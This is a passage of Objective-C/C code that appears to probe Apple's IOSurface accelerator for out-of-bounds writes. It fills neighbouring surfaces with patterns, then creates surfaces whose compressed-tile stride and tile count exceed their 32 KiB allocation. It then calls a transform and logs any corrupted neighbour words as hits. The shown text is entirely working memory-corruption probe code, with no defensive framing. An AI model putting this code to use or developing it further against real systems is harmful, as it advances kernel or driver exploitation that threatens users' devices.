        alias_fill_rect(wr, 0, 64, 32, 64, 32);
        (void)call_transform(acc, src, nb[i], wr, &warm);
    }

    const uint32_t alloc = 0x8000;            // 32 KiB of real backing
    const uint64_t strides[] = { 0x100, 0x1000, 0x4000, 0x10000, 0x40000, 0x100000 };
    int hits = 0;

    for (size_t si = 0; si < sizeof(strides) / sizeof(strides[0]); si++) {
        uint64_t stride = strides[si];
        @autoreleasepool {
            for (int i = 0; i < ALIAS_NEIGHBORS; i++)
                if (nb[i]) fill_surface_pattern(nb[i], ALIAS_NEIGH_PAT + (uint32_t)i, ALIAS_BYTES);

            NSDictionary *plane = @{
                @"IOSurfacePlaneWidth": @64,
                @"IOSurfacePlaneHeight": @32,
                @"IOSurfacePlaneBytesPerRow": @0x100,
                @"IOSurfacePlaneOffset": @0,
                @"IOSurfacePlaneSize": @(alloc),
                @"IOSurfacePlaneCompressedTileDataRegionOffset": @0,
                @"IOSurfacePlaneCompressedTileHeaderRegionOffset": @0x4000,
                @"IOSurfacePlaneBytesPerRowOfTileData": @(stride),
                @"IOSurfacePlaneBytesPerTileData": @(stride),
                @"IOSurfacePlaneCompressedTileWidth": @16,
                @"IOSurfacePlaneCompressedTileHeight": @16,
                @"IOSurfacePlaneWidthInCompressedTiles": @4,
                @"IOSurfacePlaneHeightInCompressedTiles": @((uint32_t)(stride / 0x100)),
                @"IOSurfacePlaneCompressionType": @"kIOSurfaceCompressionTypeInterchange",
            };
            IOSurfaceRef dst = make_surface(64, 32, 'BGRA', alloc,
                @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatInterchangeTiled",
                   @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeInterchange" },
                @[ plane ]);
            if (!dst) {
                log_both("tileext: stride=0x%llx surface rejected at create", stride);
                continue;
            }

            uint32_t cmd = 0;
            uint8_t rect[72];
            alias_fill_rect(rect, 0, 64, 32, 64, 32);
            mark_case("tileext", "interchange-tiled", (int64_t)stride, alloc, 0x100, 32);
            IOReturn r = call_transform(acc, src, dst, rect, &cmd);
            log_both("tileext: stride=0x%llx rows=%llu extent=%llu plane=%u -> kr=0x%x",
                     stride, (unsigned long long)(stride / 0x100),
                     (unsigned long long)(stride / 0x100 * 0x100), alloc, r);

            for (int i = 0; i < ALIAS_NEIGHBORS; i++) {
                if (!nb[i]) continue;
                size_t off = 0; uint32_t val = 0;
                if (alias_first_mismatch(nb[i], ALIAS_NEIGH_PAT + (uint32_t)i,
                                         ALIAS_BYTES, &off, &val)) {
                    int changed = scan_surface_pattern(nb[i], ALIAS_NEIGH_PAT + (uint32_t)i,
                                                       ALIAS_BYTES, &off);
                    log_both("tileext HIT stride=0x%llx nb=%d off=0x%zx val=0x%08x words=%d",
                             stride, i, off, val, changed);
                    alias_write_hit(0, (uint32_t)(stride / 0x100), 0x100, alloc, i, off, val, changed);
                    hits++;
                }
            }
            CFRelease(dst);
        }
    }

    log_both("tileext: done hits=%d", hits);
    for (int i = 0; i < ALIAS_NEIGHBORS; i++) if (nb[i]) CFRelease(nb[i]);
    CFRelease(src);
    CFRelease(acc);
    return hits;
}
